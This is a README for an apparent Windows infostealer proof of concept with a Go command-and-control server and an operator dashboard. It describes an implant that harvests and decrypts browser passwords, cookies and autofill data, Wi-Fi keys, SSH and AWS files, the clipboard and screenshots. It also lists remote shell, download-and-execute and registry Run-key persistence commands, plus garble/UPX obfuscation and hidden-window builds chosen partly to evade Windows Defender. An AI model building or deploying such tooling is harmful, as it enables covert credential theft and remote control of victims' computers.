# c2-infostealer

Windows infostealer PoC with a Go C2 server and an operator dashboard. Built as an internal feasibility spike, not production tooling.

## What it does

- Windows implant (`bin/implant.exe`) enrolls over TLS, harvests browser/system artifacts and user files, uploads loot, and stays resident for commands.
- Go C2 (`bin/server.exe`) terminates TLS, stores agents/loot/commands, retries delivered commands until a result is posted, and serves the dashboard.
- Dashboard (`web/`) is a Vite + React + shadcn/ui SPA: overview stats, host list, file explorer with breadcrumb/search/preview/download, TSV table preview, command presets, run history.

```mermaid
flowchart LR
  I[implant.exe] -- beacon / loot / results --> S[server.exe :8443]
  S -- commands in beacon reply --> I
  O[operator browser] -- Bearer token API --> S
```

## Build

Requires Go 1.23+, Node 20+. Obfuscation uses `garble` (v0.13.0) and optional UPX (in `tools/upx-5.3.1-win64/`).

```bash
cd web && npm install && npm run build
powershell -ExecutionPolicy Bypass -File scripts/build.ps1 \
  -C2 https://10.0.2.2:8443 -Token enr_test -Version 1.0.0
```

`scripts/build.ps1` produces:

| Artifact | Build |
| --- | --- |
| `bin/server.exe` | `go build -trimpath -ldflags "-s -w"` |
| `bin/implant.exe` | raw `go build`, Console subsystem |
| `bin/implant-garbled.exe` | `garble -literals -seed=random build` |
| `bin/implant-garbled-upx.exe` | garbled + `upx --best --lzma` |
| `bin/implant-stealth.exe` | garbled + `-H=windowsgui` |
| `bin/implant-stealth-upx.exe` | stealth + `upx --best --lzma` |

`-literals` (without `-tiny`): the `-tiny` output triggered host Windows Defender during linking and was skipped.

The C2 URL and enroll token are baked in as defaults via `-ldflags "-X main.defaultC2=... -X main.defaultToken=..."`; `-c2`/`-token`, `C2_ENROLL_TOKEN`, and `-interval` override them. `-version` prints the build version. `-log <path>` appends log output to a file.

## Run

```bash
./bin/server.exe -listen 0.0.0.0:8443 -data data -web web/dist
# prints: operator token (dashboard) and enroll token (implant)
```

`-token` / `-enroll` pin tokens; `-no-tls` serves plain HTTP for local dev; `-cert` / `-key` supply your own pair (self-signed is generated otherwise).

Implant on the target (or start with no arguments when defaults were baked in):

```powershell
implant.exe -c2 https://HOST:8443 -token <enroll-token>
```

Flags: `-interval <sec>`, `-once` (harvest and exit), `-log <file>`, `-version`. Dashboard login = operator token, stored in localStorage.

## Collected artifacts

| Kind | Source |
| --- | --- |
| `credentials`, `cookies`, `autofill`, `history`, `browserdb` | Chrome, Edge, Brave, Opera, Vivaldi `Login Data` / `Cookies` / `Web Data` / `History` / `Bookmarks`, decrypted with DPAPI + AES-GCM (v10) and the elevation service (`v20`, app-bound); Firefox `logins.json`, `key4.db`, `cookies.sqlite`, `prefs.js` raw (no NSS decryption) |
| `browserdb` | Raw browser DB copies plus a `browser/all.tsv.tar.gz` bundle containing only browser TSV outputs |
| `sysinfo`, `filelist`, `processes`, `clipboard`, `wifi` | Host/user/OS/CPU/IP/version; 400-entry Desktop/Documents/Downloads listing; running process list; clipboard text; Wi-Fi profiles with cleartext keys via `netsh wlan export` |
| `file` | Up to 60 matching files, 5 MiB each, from Desktop/Documents/Downloads; plus `.ssh` and `.aws` files (20 each, max 256 KiB) |
| `screenshot` | Primary display PNG via the `screenshot` command |

Reharvests overwrite the same path, so the tree stays a snapshot instead of stacking duplicates.

## Commands

| Command | Behaviour |
| --- | --- |
| `shell <cmd>` | `cmd.exe`, 90 s timeout, 1 MiB output cap, exit code recorded |
| `fetch <url>` | Download to `%TEMP%\c2fetch` and upload as `fetched/<name>` |
| `download <url> [dest]` | Download to an explicit local path (or temp) |
| `exec <url> [args...]` | Download and start a process (`.bat`/`.cmd` via `cmd /c`) |
| `upload <path>` | Upload a local file as `uploads/<name>` (max 32 MiB) |
| `ls <path>` | Directory listing returned in the command result (max 500 entries) |
| `screenshot` | Capture primary display and upload a PNG |
| `clipboard` | Upload clipboard text |
| `wifi` | Export Wi-Fi profiles and keys |
| `ps` | Return process list in the command result |
| `persist` / `unpersist` | Add/remove `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\c2svc` |
| `reharvest` | Re-run every collector |
| `sleep <sec>` | Change beacon interval |
| `exit` | Post result and stop the process |

Commands move `queued → delivered → ok/error`. If no result arrives before the next beacon, a delivered command is retried (up to 3 attempts) and then marked `error`.

## API

All admin routes accept `Authorization: Bearer <operator-token>` only (query-string tokens were removed); implant routes require `X-Enroll-Token`.

- `POST /api/beacon`, `POST /api/beacon/result`, `POST /api/loot` (implant)
- `GET /api/agents`, `GET|DELETE /api/agents/{id}`, `POST /api/agents/{id}/command`
- `GET /api/loot/{id}`, `GET /api/loot/{id}/raw`
- `GET /api/stats`, `GET /api/health`

Liveness is computed per agent from `max(45s, 2 × beacon interval)` and persisted. Store reads return snapshot copies; command history, loot metadata, and agent state use deep copies under the store lock.

## Known limits

- **App-bound `v20` needs a caller path under the browser install directory.** The elevation service validates the caller against the path Chrome/Brave/Edge encrypted under, so the implant must run from e.g. `C:\Program Files\BraveSoftware\Brave-Browser\`. From anywhere else `v20` values are reported as `[v20 app-bound]` / `[undecrypted]`; `v10` (late-2024 and older DBs) works from any path.
  - Edge 158 registers an elevation IID that is not yet mapped here, so Edge cookies stay undecrypted even from Edge's directory.
- Firefox logins/cookies are shipped raw (NSS/KDBX not implemented).
- TLS is self-signed and unpinned (`InsecureSkipVerify`); no HTTP proxy support.
- Wi-Fi export depends on the WLAN AutoConfig service; clipboard captures text only; screenshot captures the primary display through GDI.
- No watchdog/self-update; persistence is HKCU Run only; 60-file / 5 MiB caps; no chunked/resumable uploads; no CI; no browser extension coverage.

## Layout

```
cmd/implant        beacon loop, command execution, uploads, persistence
cmd/server         flags, TLS bootstrap, HTTP server
internal/protocol  shared wire types
internal/server    state store, REST API, static SPA serving
internal/implant   collectors (DPAPI, AES-GCM, elevation-service COM, GDI, Win32)
scripts            PowerShell build + garble/UPX pipeline
web                Vite/React/shadcn dashboard
```
